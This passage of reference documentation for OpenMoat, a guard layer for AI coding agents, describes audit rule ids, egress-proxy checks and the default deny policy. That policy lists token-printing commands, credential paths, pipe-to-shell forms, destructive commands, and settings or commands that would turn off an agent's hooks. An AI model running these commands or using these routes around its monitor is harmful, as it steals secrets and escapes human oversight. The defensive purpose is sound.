| `mcp-proxy`, `mcp-tool-held`, `mcp-unattributed`, `mcp-server-request` | allow, deny | audit rows of `openmoat mcp proxy` (host `mcp-proxy`, with the session and call id of the hook's decision it matched): a call passed to the server; refused because the tool's or prompt's definition (title, description, input or output schema, annotations) is not the one a person accepted; refused because no hook decision names that exact call (ADR-045); a request the server sent the agent (`sampling/createMessage`, `elicitation/create`, …), recorded under the session the proxy served last, or refused (deny) when a sampling request asks for the session's context (`includeContext` other than `none`, ADR-069). A call the policy denies at the proxy carries the policy's rules (§8) |
| `mcp-server-text` | allow | a row `openmoat mcp proxy` records under an agent's own host and session, before it passes that session's first call to a wrapped server, for the server's accepted `initialize` instructions (tool `mcp__<server>__initialize`): text the model read that the server wrote, so the session counts as having read untrusted content (ADR-069) |
| `protection-required` | deny | the agent is below the protection level `require:` asks of it (§9.2): every call, ungoverned tools included, until it meets it; the reason names which policy asks, what is missing and the step that fixes it (ADR-064) |
| `kernel-error` | deny | `openmoat guard` could not evaluate at all: missing state directory, malformed payload, unreadable policy, a repository policy that cannot be read or parsed (§10); exit 2 |
| `repo:<id>` | from its list | a rule of the project's repository policy (§10) |
| `ungoverned` | defer (allow for Cursor) | the host tool is outside policy scope (for example Claude Code `Task`, or `Shell` under Cursor's `preToolUse`, which `beforeShellExecution` already governs); recorded, not evaluated. The host decides it as if no hook had answered; Cursor's hooks have no such answer, so there it is allowed |
| `config-change` | allow | a Claude Code `ConfigChange` for a settings file that is not pinned, or still matches the lock apart from settings drift (§8); a change that names no file is allowed only while every pinned file matches the lock apart from settings drift; recorded |
| `project-settings` | deny | a Claude Code `ConfigChange` for a project's `.claude/settings.json` or `.claude/settings.local.json` (or a `/settings-review` copy of one, or, when the change names no file, the one in the session's directory or its project root) that sets `disableAllHooks`, `hooks`, `env`, `apiKeyHelper`, `awsAuthRefresh`, `awsCredentialExport`, `otelHeadersHelper`, `statusLine`, `subagentStatusLine`, `fileSuggestion`, an enabled plugin, `extraKnownMarketplaces`, `enableAllProjectMcpServers` or `enabledMcpjsonServers` (any value but `false`, `null`, `""`, `{}` or `[]`; Claude Code starts those MCP servers, which runs their commands, though their tool calls stay held by their pins), or `sandbox` beyond `{"enabled": true}`, that cannot be read or parsed, or whose bytes changed between the check and the decision; the session keeps its previous settings. Permission lists and modes still load: the hook decides every call in every mode (THREAT_MODEL §5). Also an agent's write whose content turns a host's hook off in a project settings file the policy only reviews (`runs-later`): `[features] hooks = false` or `codex_hooks = false` in `.codex/config.toml`, an `extensions` entry in `.pi/settings.json` that excludes OpenMoat's extension, a `plugin`/`plugins` entry `-openmoat` or `-*` or a `policies` deny of OpenMoat's plugin in `opencode.json[c]` or `.opencode/opencode.json[c]`. Decided when the content is known (a whole-file write, an edit found in the file, an `apply_patch` that replays); other changes to those files keep `runs-later` |
| `session-taint` | review | earlier calls of the session read secret material or untrusted content, and this call could carry the secret out or persist the content (§4.1) |
| `injected-input` | review | a shell command or write uses a host, path or command that came from untrusted output the session read, and the policy does not allow that part on its own (§4.1.2) |
| `mcp-cross-server` | review | an MCP call carries a piece of text (an address, an email address, a long token, a run of eight words) that another wrapped server returned earlier in the session into a tool that writes or sends, and neither server is in `mcp.flow_trusted` (§8, ADR-058) |
| `protected-contents` | review | the call reads a folder that holds paths a deny rule names (`cp -r ~/.codex x`, `grep -r . ~/.gemini`, `ls ~/.codex`), or writes into one (`tar xf a.tar -C ~/.config`): the folder rule (§3.2, ADR-038) |
| `session-written-code` | review | the call runs a file the same host session wrote (`python3 x.py`, `bash x.sh`, `./x`) and no OS sandbox from OpenMoat holds it (§4.3, ADR-039) |
| `unattended` | review | the policy says `unattended: review`, the call would be a `defer`, and the agent runs in a mode in which it runs such a call with no person asked (§5.4, ADR-102); the agent receives it as a deny that says how to approve it |
| `request-rule` | deny, review | a request to a `requests:` host its rules refuse, read in a shell command or a fetch tool's URL (deny), or one the hook cannot read in full (a URL, host or method made at run time, options from a file) where a rule could refuse it (review); at `openmoat proxy`, a request refused inside a terminated tunnel or as plain HTTP, and a connection to such a host it cannot terminate under `requests_untrusted: refuse` (deny) (§2.3, ADR-062) |
| `push-secret` | deny | a commit a `git push` or `gh pr create` would publish adds a known token format or a brokered secret's value (§4.2) |
| `push-runs-later` | review | the session read untrusted content or a secret, and the push changes a file `runs-later` names (§4.2) |
| `push-unchecked` | review | what a push would publish could not be checked within 10 s or 8 MiB, or where it runs is not known (§4.2) |
| `diff-path`, `diff-secret` | deny | `openmoat policy check-diff` only ([MERGE_CHECK.md](MERGE_CHECK.md), ADR-050): a changed path that leaves the repository or is not a file name; an added line that holds a known token format (the push check's scanner, §4.2) |
| `diff-policy`, `diff-link`, `diff-submodule`, `diff-unchecked` | review | `openmoat policy check-diff` only: a change to a policy file the check read; a symbolic link the change makes, with where it points; a submodule it changes; a diff too large to search its added lines |
| `diff-package-near-miss`, `diff-install-script`, `diff-package-source`, `diff-lock-integrity`, `diff-ci-pr-target`, `diff-ci-permissions`, `diff-ci-unpinned`, `diff-ci-injection`, `diff-ci-secret-out`, `diff-pipe-to-shell`, `diff-decode-exec`, `diff-python-startup`, `diff-docker-remote-add`, `diff-encoded-blob`, `diff-private-key`, `diff-env-secret`, `diff-new-host` | each its own; `check_diff.levels` sets them | `openmoat policy check-diff` only: the content checks of an added line ([MERGE_CHECK.md](MERGE_CHECK.md#content-checks), ADR-055) |
| `approved-session` | allow | a `review` for a shell command that a person granted with `openmoat allow` for this host session (§8.2) |
| `approved-<n>` | allow | a standing rule in `~/.moat/policy.d/approved.yaml` written by `openmoat allow --always` or `--site`, or a directory grant from `--dir`, while it is in force (`--for`, §8.2) |
| `proxy-address`, `proxy-sni`, `proxy-request`, `proxy-upstream`, `proxy-secret`, `proxy-secret-route`, `proxy-tls`, `proxy-port`, `proxy-session`, `proxy-capacity`, `proxy-audit` | deny | `openmoat proxy` refused a connection: a loopback, link-local, metadata, or unnamed private destination, a TLS server name that does not match the CONNECT host or is encrypted (ECH), a request it does not serve, a destination it could not reach, a brokered secret sent to a host other than its own, a request to a secret's host that its `allow` rules do not name (§2.1, ADR-043), a terminated tunnel whose TLS handshake failed or whose upstream certificate did not verify (§2.1), an allowed host on a port no rule names, a request without a valid session credential, or over its session's share of the connections (§9, ADR-044), (counted, without a host) connections over its capacity, or a connection it could not record (§2.1, §5.2) |
| `proxy-credential`, `session-start` | allow (audit only) | the row Claude Code's `SessionStart` hook records when it issues the session its credential for `openmoat proxy`, which the proxy folds the session's taint with (§9, ADR-044); or a session start that issued none (the reason says why) |

### 5.2 `openmoat proxy`

`openmoat proxy` decides each connection's host with the same policy and matcher as a fetch
tool's URL. Each host is one `fetch` atom, so `fetch` and `net` lists both apply, deny rules
first. Differences from the hook:

- The proxy cannot prompt. A host whose verdict is `review` is refused, and so is a host with
  no rule under the default policy (`defaults: fetch: review`). To open a host to the proxy,
  allow it in a `net` or `fetch` list.
- Ports count. A host pattern without a port (`example.com`, `*.example.com`, `*`)
  allows its hosts on 443 and 80 only. A pattern `host:port` (`example.com:8443`,
  `*.example.com:8443`, `10.0.0.5:5432`) allows the hosts its host part matches on that
  one port, whether or not a pattern without a port names them. Any other port of an
  allowed host is refused with `proxy-port`. The port is decimal digits, 1 to 65535,
  with no sign and no leading zero; IPv6 addresses take no port and are reached on 443
  and 80 only. `openmoat policy lint` warns about a port written any other way
  (`example.com:*`, `example.com:0`, `[::1]:8443`), which matches nothing. Deny rules
  hold on every port (`*:22` denies port 22 everywhere), and an exclusion without a port
  (`!evil.example.com`) excludes the host on every port of the patterns in its own
  group's list, as every exclusion does (§3.2): with `web: ['*.example.com',
  '!evil.example.com']` and another group `alt: ['*.example.com:8443']`,
  `evil.example.com:8443` is allowed by `alt`. Put the exclusion in each group whose
  patterns would match the host. The hook decides by host alone: a `host:port` allow
  pattern matches no tool call there, and no host without a port at the proxy either
  (`*:8443` is no glob over IPv6 text such as `2001:db8::8443`), so list the bare host
  too when the hook should allow it.
- A `fetch` allow opens the host to every method through the proxy, including requests with a
  body. Inside a CONNECT tunnel the method cannot be seen, except to a host whose
  brokered secret says `tls: terminate` (§2.1) or whose `requests:` entry the proxy holds,
  for a session that trusts the proxy CA (§2.3); there each request is checked against the
  host's request rules.
- Loopback, link-local, cloud metadata (`metadata.google.internal`, `metadata.goog`,
  `100.100.100.200`, `fd00:ec2::254`) and non-unicast destinations are refused whatever the
  policy allows. This applies to the name as written and to every address it resolves to.
  `local-net` and an allow for `localhost` do not reach this machine through the proxy,
  and neither does an allow naming one of its other addresses (its LAN or public IPv4 or
  IPv6 address), which is refused once the proxy has connected and seen both ends
  share it.
- Private and shared addresses are refused unless the policy names them: `10.0.0.0/8`,
  `172.16.0.0/12`, `192.168.0.0/16`, `100.64.0.0/10` (CGNAT), `198.18.0.0/15`
  (benchmarking), `192.0.0.0/24` (IETF protocol), `240.0.0.0/4` (reserved; some clouds
  use it inside a private network), `fc00::/7` (unique local) and `fec0::/10`
  (deprecated site-local), including IPv4-mapped,
  IPv4-compatible, IPv4-translated (`::ffff:0:a.b.c.d`) and NAT64 spellings, and the IPv4 addresses a 6to4 (`2002::/16`) or
  Teredo (`2001::/32`: client and server) address leads to. This is checked on the name as written and on
  every address it resolves to. One such address refuses the whole name, so a wildcard
  allow whose name resolves into the LAN (DNS rebinding) does not reach it.
  To open one, list the address in a `net` or `fetch` allow, either exactly
  (`10.0.0.5`, `fd12::7`) or as a glob that starts with a digit or contains `:`
  (`192.168.1.*`, `fd12::*`). There is no CIDR syntax. The pattern is matched against
  the resolved address in canonical text form (`::ffff:10.0.0.5` is matched as
  `10.0.0.5`; a NAT64 or IPv4-compatible address only by its IPv6 text). A deny rule
  matching that text still wins. An IPv4 pattern with a port (`10.0.0.5:5432`) opens the
  address on that port only, and an exclusion (`!10.0.0.9`) holds on every port. Patterns
  starting with `*`, `?`, `[` or `{`, and name patterns such as `*.corp.example`, never
  open a private address. A pattern with a port is judged by the part before the port:
  `fac*:5432` is a name on port 5432 and opens no unique local address such as
  `fd00::1:5432`, although that address's text matches it.
- A deny rule naming an address (`net: ["203.0.113.7"]`, `2001:db8::*`) holds for every
  name that resolves to it, public addresses included: one such address refuses the name.
- Names are resolved as fully qualified (`example.com.`), so the resolver never tries a
  search domain first (`example.com.corp.internal`, where a wildcard record could answer
  for it). On Windows the name is resolved as written; its resolver appends no search
  suffix to a name with a dot by default.
- In `openmoat run`, where every request carries the session's credential (ADR-027),
  an open connection is checked against the session's taint again every second, and
  closed, with a `session-taint` row, when the session has read secret material since it
  opened and its host is no longer one the taint allows.
- Connections refused before a request is read, because the proxy holds all the
  connections it may (`503`), are recorded as `proxy-capacity` rows without a host: the
  first at once, then one row per 10 seconds with the count since.

### 5.3 What an operating-system layer can enforce

The policy compiler (ADR-019) derives from `policy.yaml` what an OS layer (a host's
sandbox, Seatbelt, Landlock, the egress proxy) enforces. `openmoat policy compile [--format
json]` prints it. The host sandboxes of Claude Code, Codex and Cursor (§9) and the
Seatbelt and Landlock rules of `openmoat run` are generated from it.

- **OS-enforceable:** `fs.read`, `fs.write`, `net` and `fetch` rules and their defaults.
  Patterns are expanded for the session (`~`, `${project}`, both spellings of a linked
  root), and `!` exclusions are kept.
- **Decide-only:** `shell`, `env.read`, `env.set`, `mcp` and `executables`. An OS layer
  cannot see a command line, a variable or a tool name, so only the hook applies these.
- **`review` and `defer` become deny.** An OS layer can only allow or deny. A `review` or
  `defer` rule, or a `review` or `defer` default, is denied there (ADR-025). The hook still
  holds for review, or defers, the tool calls it sees. Each such
  narrowing is listed as a loss.
- **Never wider, except listed allowances.** Whatever a backend cannot represent
  exactly, it narrows and reports. An OS layer is wider than the hook only by an
  allowance (ADR-021): `sandbox.read_roots` (§9), which `policy compile` prints under
  `allowances`, and what a host needs to run, which `openmoat sandbox show` lists. Network
  to the cloud-metadata hosts (`moat.cloud-metadata`) is denied whatever the policy says.

### 5.4 When no one is asked (`unattended:`)

A `defer` leaves the call to the agent's own permission flow (ADR-025). Some agents have
modes in which that flow asks no one: it runs the call. `unattended: review` in your own
policy holds such a call for review instead (ADR-102):

```yaml
unattended: review    # default defer
```

- **Which modes count.** Only what the agent's hook can see, as each agent's spec states:
  Claude Code's `permission_mode` `bypassPermissions` or `auto` in the payload, and
  `acceptEdits` for a file write or a `mkdir`, `touch`, `rm`, `rmdir`, `mv`, `cp` or `sed`
  command (what that mode approves unasked; OpenMoat counts these wherever the paths are);
  pi without a screen (print and JSON mode); Hermes Agent in YOLO mode or with approvals
  off, and Antigravity CLI with `toolPermission: always-proceed`, as `openmoat guard` reads
  them from the hook's variables and the agent's settings. A mode that refuses what it
  would ask about (Claude Code's `dontAsk`) is not one: a deferred call does not run there.
  `cline --auto-approve`, OpenCode 2's `--auto`, Codex's approval policy `never`, Gemini
  CLI's `--yolo` and GitHub Copilot CLI's `--allow-all-tools` are flags or settings the hook
  is not shown, so they are not detected (ADR-102 lists why).
- **What changes.** A call that would be a `defer` becomes a `review` with the rule
  `unattended` (the `default` and other rules stay). The review is then what the agent
  makes of any review: Claude Code still puts a hook's question to the person in `auto` and
  `acceptEdits`, so you are asked; where no one is asked (`bypassPermissions`, pi without a
  screen, an agent that approves reviews unseen) it reaches the agent as a deny that says
  how to approve it: `openmoat`, `openmoat allow --last`, or the approvals channel
  (APPROVALS.md), which can approve it from your phone. An `allow`, a `review` and a
  `deny` are as before, and so is a tool OpenMoat does not govern (`ungoverned`).
- **Older OpenMoat.** A release from before this key does not know it and refuses the
  policy (unknown keys are rejected, §1), so its guard denies every call: update the binary on every machine that reads
  the policy before you add it.
- **Who may set it.** The person's policy only, pinned by the lock like every other key: a
  repository policy (§10) or a pack (§11) with the key does not parse.
- **Why `defer` is the default.** Under the default policy most commands an agent runs
  defer; with `review` every one of them waits for `openmoat allow` in such a mode, which
  is the point for a run nobody watches and a stop for one a person watches with the
  prompts off. Set it where agents run unattended (a CI job, a scheduled run, `claude -p`
  in `bypassPermissions`).

## 6. The default policy, in one table

| List | Rule id | What it covers |
|---|---|---|
| deny | `secrets-paths` | read **and** write of `~/.ssh`, `~/.aws`, `~/.gnupg`, `~/.kube`, `~/.config/gh`, `~/.netrc`, `~/.authinfo{,.gpg}`, `~/.docker/config.json`, `~/.config/containers/auth.json` (Podman, Buildah), `~/.config/doctl/config.yaml`, `~/.config/gcloud`, `~/.azure`, `~/.git-credentials`, `~/.npmrc`, `~/.pypirc`, `~/.cargo/credentials{,.toml}`, `~/.gem/credentials`, `~/.pgpass`, `~/.my.cnf`, `~/.mylogin.cnf`, `~/.vault-token`, `~/.terraform.d/credentials.tfrc.json`, `~/.config/op`, `~/.password-store`, `~/.local/share/keyrings`, `~/.zsh_history`, `~/.bash_history`, `.env`, `.env.*` (except `.env.example`, `.env.sample`, `.env.template`, `.env.dist`, `.env.*.example`, `.env.*.sample`, `.env.*.template`), `.envrc`, keychains; commands that print a stored token or password: `gh auth token`, `gh auth status --show-token`/`-t`, `gcloud auth print-access-token`/`print-identity-token`, `az account get-access-token`, `aws configure export-credentials`, `aws configure get *secret*`, `kubectl config view --raw`, `git credential fill`, `git credential-<helper> get`, `security find-generic-password`/`find-internet-password` with `-w` or `-g`, `security dump-keychain`, `secret-tool lookup` (the Linux keyring), `vault kv get`, `vault read`, `vault print token`, `op read`, `op item get --reveal`, `heroku auth:token`, and `pass` with any argument (`pass NAME`, `pass show`, `pass grep`, …) except `ls`, `list`, `find`, `search`, `init`, `insert`, `add`, `rm`, `remove`, `delete`, `mv`, `rename`, `cp`, `copy`, `git`, `help`, `version`, which print no password (`pass` alone lists names) |
| deny | `build-credentials` | read **and** write of `~/.m2/settings.xml`, `~/.m2/settings-security.xml` and `~/.gradle/gradle.properties` (repository passwords, signing keys, tokens) by the agent: a shell command naming them, the file tools, MCP arguments. `hook_only` (§2): the host sandboxes and `openmoat run` do not deny them, so `mvn` and `gradle` keep reading their settings there, and `mvn package` or `./gradlew build` keep their verdict. The caches (`~/.m2/repository`, `~/.gradle/caches`) are not covered |
| deny | `kerberos-tickets` | read **and** write of the Kerberos ticket caches in the temp folder, `/tmp/krb5cc_*` as a file or a directory. `hook_only` (§2) for the host sandboxes, which cannot deny a glob inside the temp folder they grant; `openmoat run` applies it in its sandbox and adds the cache `KRB5CCNAME` names |
| deny | `agent-credentials` | read **and** write by the agent of the files where each supported AI agent keeps its login, provider keys and OAuth tokens: Claude Code's `.credentials.json` and the Anthropic profiles in `~/.config/anthropic`, Codex's `auth.json` and `.credentials.json`, GitHub Copilot CLI's `config.json` (its login without a keychain), `mcp-oauth-config/` and `mcp-secrets/`, pi's `auth.json`, `models.json` and `mcp-auth.json`, Gemini CLI's `oauth_creds.json`, MCP and A2A token files (also in `~/.cache/.gemini`) and `gemini-credentials.json`, OpenCode's `auth.json`, `mcp-auth.json` and `opencode*.db` in `~/.local/share/opencode`, Hermes Agent's `auth.json`, `.anthropic_oauth.json`, `mcp-tokens/`, `vault/`, `webapp/`, `browser-profile/` and the other secret files its own file tools refuse (in its home and each profile), OpenClaw's sign-in databases, `credentials/`, `secrets.json` and older sign-in files, the Continue CLI's `~/.continue/auth.json` and `mcp-remote`'s `~/.mcp-auth/`, the Cline CLI's `~/.cline/data/settings/providers.json` and `~/.cline/data/db/connectors.db`, goose's `~/.config/goose/secrets.yaml` (where it keeps provider keys when its keyring is off), and the Antigravity CLI's `~/.gemini/antigravity/mcp_oauth_tokens.json` (its account sign-in is in the OS keyring); a moved agent directory (`CLAUDE_CONFIG_DIR`, `CODEX_HOME`, `PI_CODING_AGENT_DIR`, `GEMINI_CLI_HOME`, `COPILOT_HOME`, `OPENCLAW_STATE_DIR`, `HERMES_HOME`) is followed as for `kernel-self`. Also the agents' commands that print a stored key or token: `pi auth print-api-key`, `pi auth print-bearer-token`, OpenCode 2's `opencode auth export`. The paths come from each agent's spec (`protect.rs`). The OS sandboxes deny them to the commands an agent runs too (ADR-054); the agents' own sandboxes do not confine the agent, which still signs in, and `openmoat run` keeps the running agent's own login readable. Cursor's store is not documented and is not listed; OpenCode's `XDG_DATA_HOME` is not followed |
| deny | `env-secrets` | reading `*_KEY`, `*_TOKEN`, `*_SECRET`, `*_PASSWORD`, `AWS_*`, `GITHUB_TOKEN`, `NPM_TOKEN`, `*_PASS`, `*_PASSWD`, `*_PWD`, `PGPASSWORD`, `*_CREDENTIALS`, `*_DSN`, `DATABASE_URL`, `*_DATABASE_URL`, `REDIS_URL`, `MONGODB_URI`, `MONGO_URL`. A test of whether the variable is set is not a read (§3.1): `[ -n "$GITHUB_TOKEN" ]`, `[ -z … ]`, `test -n`, `[[ -n $X ]]` with the single variable as the operand, `${#X}`, `${X:+word}` and `${X+word}`; every other use is (`echo ${X:0:4}`, `y=$X`, `[ "$X" = … ]`, `${X:+$X}`) |
| deny | `env-dump` | `env`, `printenv`, `set`, `export`, `declare`, `typeset` with no arguments (or only `-0`, `-p`, `-x`), also by absolute path: they print every variable, secrets included. `printenv NAME` is an `env.read` of `NAME`. A read of `/proc/<pid>/environ` (also `/proc/self/…` and `/proc/<pid>/task/<tid>/…`) is the atom `@proc-environ <path>`, which this rule denies; it is not a path rule, so no OS sandbox is asked to deny a glob under `/proc`. Inline interpreter code that reads the whole environment is the atom `@env-dump <expression>` (§3.1), which this rule denies; `__import__('os')` counts as `os`. A listing piped straight into a filter that keeps only the names is not a dump: its atom is `env @names-only` (also `printenv`, `set`, `export -p`, …), for exactly `cut -d= -f1` (the options attached, separate or as `--delimiter`/`--fields`, `-s` allowed), `sed 's/=.*//'` or `sed -E 's/=.*$//'` (any delimiter, one script, no file), and `awk -F= '{print $1}'`; any other consumer passes values on and leaves the dump as it is (`| grep`, `| sort`, `| head`, `| cut -d= -f2`, `| base64`, `| tee`) |
| deny | `env-poison` | setting `PATH`, `LD_PRELOAD`, `LD_LIBRARY_PATH`, `DYLD_*`, `NODE_OPTIONS`, `PYTHONPATH`, `GIT_*`, `EDITOR`, `VISUAL`, `BASH_ENV`, `ENV`, `PROMPT_COMMAND`, `MOAT_*`. An assignment whose value changes nothing about what later commands run is not an `env.set` (`shell/tokens.rs`): an editor variable (`GIT_EDITOR`, `GIT_SEQUENCE_EDITOR`, `EDITOR`, `VISUAL`) set to `true`, `:` or `cat`, and `PATH` kept as `$PATH` or set to system directories only (`/usr/bin`, `/bin`, `/usr/sbin`, `/sbin`, `/usr/local/bin`, in any order), prefixed, exported or given to `env`; a `PATH` that adds any other directory (`/tmp`, `$PWD/bin`, `.`, `~/.local/bin`), is empty or ends in `:` is still poison |
| deny | `pipe-to-shell` | `curl`/`wget` output, or any decoded/decompressed stream (`base64 -d/-D/--decode`, `openssl … -d`, `xxd -r`, `gunzip`, `zcat`, `gzip -d`, …), piped into a shell or interpreter that reads its program from stdin (`sh`, `bash`, `zsh`, `dash`, `ksh`, `fish`, `python*`, `node`, `perl`, `ruby`, `php`, `deno`, `bun`, `pwsh`; also `source`/`.` of `/dev/stdin` and `xargs` starting one of them), matched on the canonical `<stages> | <interpreter>` pipeline (§3.1), which a download substituted into a shell's program text also gives (`sh -c "$(curl …)"`, `eval "$(curl …)"`), so an interpreter given its program on the line (`| python3 -I -c CODE`, `| node -e CODE`, `| perl -ne CODE`) reads the stream as data and is not matched, like `| jq` or `| grep`; `eval` |
| deny | `destructive` | any write to a raw disk (`/dev/disk*`, `/dev/sd*`, `/dev/nvme*`, …), and any write to the home directory or the root itself (`fs.write` of exactly `~` and `/`, however the path is spelt: `~/`, `$HOME`, `${HOME}`, `/Users/me/`, `~/x/..`), so removing, moving or replacing them with any program and flags; this also denies a command that changes that directory itself (`touch ~`, `chmod 700 ~`) or copies into it entries whose names the command line does not show (`rsync -a dist/ ~/`, `cp * ~/`), while a copy or move of named files into it writes those entries (`cp f ~/` writes `~/f`, which the default policy defers, §3.1), as do writes below them (`mkdir ~/x`, `rm -rf ~/tmp/build`) are unaffected; `rm` of an unexpanded `/*`, `~/*`, `$HOME/*`, `${HOME}/*` or of `//`, and `rm -rf --no-preserve-root`, `git push --force*`/`-f*` (also after the remote, bundled as `-uf`, and a `+refspec` such as `+main` or `+HEAD:main`), remote branch deletion (`git push origin :main`, `--delete`, `-d`), the prefixes of `--force` and `--delete` git accepts as abbreviations (`--for*`, `--de*`; `--mirror` and `--prune` are not denied and defer like any other push), `git reset --hard`, `git clean -fdx`, `git stash drop/clear`, `sudo`, `mkfs`, `dd if=`, `shutdown`, `reboot`; `git branch -D` needs review instead (`destructive-recoverable`) |
| deny | `kernel-self` | reads of OpenMoat's state beside the policy: `~/.moat/audit.db*`, `policy.lock`, `hosts.json`, `approvals.json`, `trust.json`, `allowed_signers`, `mcp/`, `proxy.key` (the key `openmoat proxy` checks session credentials with, ADR-044) and `proxy-ca/` (the proxy CA's key and certificate, ADR-043), `snapshots/` (workspace snapshots, ADR-085), `delivery/` (audit delivery's keys and tokens, ADR-081) (and `snapshots/`, `delivery/` and `audit.db*`, `policy.lock`, `proxy.key` and `proxy-ca/` in any `.moat/`), while `~/.moat/policy.yaml` stays readable; writes to `~/.moat`, `~/.codex`, anything under a `.moat/` directory, host hook/settings files, and to the directories `~/.moat`, `~/.claude`, `~/.codex`, `~/.cursor` (and `.moat`, `.claude`, `.codex`, `.cursor` anywhere) themselves, and the same paths in the directories `MOAT_HOME`, `CLAUDE_CONFIG_DIR`, `CODEX_HOME`, `CURSOR_CONFIG_DIR` and `COPILOT_HOME` name (§3.2), so they cannot be renamed, deleted or replaced by a link; OpenClaw's state directory `~/.openclaw` itself, its configuration `~/.openclaw/openclaw.json`, the plugin `openmoat init` writes (`~/.openclaw/openmoat` and `~/.openclaw/openmoat/**`) and its state database `~/.openclaw/state/**`; GitHub Copilot CLI's `~/.copilot` itself, its `hooks` directory and everything in it, `settings.json` and `config.json` (and the same below any `.copilot`), and a repository's `.github/copilot/settings.json` and `settings.local.json`, whose `disableAllHooks` turns every hook off; pi's `~/.pi` and agent directory `~/.pi/agent` themselves, its `extensions` directory, the extension `openmoat init` writes (`~/.pi/agent/extensions/openmoat.js`), its `settings.json` and its project trust decisions `trust.json`, also where `PI_CODING_AGENT_DIR` puts them; Gemini CLI's directory `~/.gemini` (and `.gemini` anywhere) itself, its `settings.json` there and in any project, and `~/.gemini/trustedFolders.json`, also where `GEMINI_CLI_HOME` puts them; OpenCode's configuration directory `~/.config/opencode` itself, its `plugins` and `plugin` directories, the plugin `openmoat init` writes (`plugins/openmoat.js`) and the configuration files whose `plugin` list loads plugins before it (`config.json`, `opencode.json`, `opencode.jsonc` and the old TOML `config`), also where `XDG_CONFIG_HOME` puts them, and `~/.opencode` itself with its `plugins`, `plugin`, `opencode.json` and `opencode.jsonc`; starting OpenCode without plugins (`opencode … --pure`, also through `npx`/`bunx`/`pnpx opencode-ai`, and setting `OPENCODE_PURE`, an `env.set`), `opencode upgrade --major` (which replaces OpenCode 1 with OpenCode 2, which does not load OpenMoat's plugin) and `opencode plugin --global` (`-g`), which adds a plugin to the global configuration; Hermes Agent's home `~/.hermes` itself, its `config.yaml` (which holds OpenMoat's hook), `shell-hooks-allowlist.json` (without which its gateway, cron and ACP sessions skip the hook), `.env` (which can set `HERMES_SAFE_MODE`), `active_profile`, `plugins`, `hooks` and `agent-hooks` and everything in them, and the `profiles` folder itself, also where `HERMES_HOME` puts them; setting `HERMES_SAFE_MODE`, which starts Hermes with no shell hook; `hermes config set hooks…`, `approvals…`, `plugins…` and `HERMES_SAFE_MODE`, `hermes hooks revoke` and `hermes profile use`, also by absolute path and after other options; the Cline CLI's `~/.cline` itself, its `hooks` and `plugins` directories and everything in them, and `~/Documents/Cline/Hooks` with everything in it; goose's `~/.config/goose` itself, its `config.yaml` and `settings.json`, any `.config/goose/settings.json` and `settings.local.json`, and the plugin directories `~/.agents/plugins` and a project's `.agents/plugins` with everything in them (OpenMoat's plugin is one of them); the Antigravity CLI's `~/.gemini/config` and `~/.gemini/antigravity-cli` themselves, the hook file `~/.gemini/config/hooks.json`, the `settings.json` beside it (its `permissions`, `toolPermission` and `trustedWorkspaces`), its MCP files and plugins in `~/.gemini/config` and any project's `.agents/hooks.json` and `.agents/mcp_config.json`; any `bin/openmoat`, `bin/moat` or their `.exe` (the binary every hook runs, under its name and `moat`, its name up to 0.7.0), and Scoop's `apps/openmoat/current` and `apps/moat/current` junctions and the binaries in each `apps/<package>/<version>` (ADR-016); `openmoat policy/init/doctor/allow/edit/secret/trust/uninstall`, `openmoat sandbox sync`, `openmoat proxy install/uninstall`, `openmoat proxy ca init`, `openmoat audit anchor`, `openmoat provenance --write-notes`, `openmoat mcp accept/wrap/unwrap`, `openmoat restore` and `openmoat snapshot` (ADR-085) from an agent, by either name, also by absolute path (`*/openmoat …`, `*/moat …`), except the read-only forms `openmoat-readonly` allows (`--help`/`-h`/`help`, `--version`/`-V`, `<command> --help`, `policy lint FILE`, `policy check …`, `demo`: they read no state and change nothing), under another name that reaches the binary the policy lock records (a link `/tmp/x`, or a name on the search path that resolves to it: the command is also decided as `openmoat …`, and only that spelling's deny and review count), in any case where file names ignore case (`OpenMoat allow` on macOS and Windows) and under the pseudo-terminal wrappers `script`, `expect`, `unbuffer` (ADR-011), also by absolute path, Python `pty.spawn(…)`, `tmux`/`screen` and `osascript` (ADR-014); under those wrappers any `openmoat` command, a bare `openmoat` included, since its home screen asks questions at a terminal; stopping, disabling, masking, killing, editing or reverting the proxy service with `systemctl` (`moat-proxy`) and `bootout`, `unload`, `disable`, `remove` or `kill` of it with `launchctl` (`dev.openmoat.proxy`), which only `openmoat proxy uninstall` removes |
| allow | `openmoat-readonly` | OpenMoat's own commands that read no state and change nothing, by either name and by path (`target/debug/openmoat`): `--help`, `-h`, `help`, `--version`, `-V`, `<command> --help` (one subcommand word, or `policy`/`mcp`/`proxy`/`sandbox`/`audit` and one), `policy lint FILE` (the file is an `fs.read`, decided by the path rules), `policy check …` and `demo`. `kernel-self` takes exactly these forms out of its denies; `openmoat allow -- --help`, a wrapped command (`script … openmoat allow --help`) and a second command on the line (`openmoat --help; openmoat allow --last`) stay denied |
| deny | `agent-folders` | writes to the folders `.github` and `.github/copilot` themselves, at any depth, so they cannot be renamed away and back around `.github/copilot/settings.json` (`mv .github g`). `hook_only` (§2): the host sandboxes and `openmoat run` do not deny them, so a sandboxed command may still create a `.github` (a clone, a package that ships one) |
| deny | `managed-settings` | since 0.17.0: writes to the agents' system-wide settings, which outrank the user's and the project's and can turn every hook off: Claude Code's managed settings folder (`/Library/Application Support/ClaudeCode/`, `/etc/claude-code/`, `C:/Program Files/ClaudeCode/`: `managed-settings.json`, `managed-settings.d/`, `managed-mcp.json`), Gemini CLI's system settings and defaults (`/Library/Application Support/GeminiCli/`, `/etc/gemini-cli/`, `C:/ProgramData/gemini-cli/`) and Codex's (`/etc/codex/`, `C:/ProgramData/OpenAI/Codex/`); the folders are generated from each host spec's `system_settings`. An administrator deploys them; on WSL `/etc/claude-code` is writable by the user. `hook_only` (§2): the host sandboxes grant no write there |
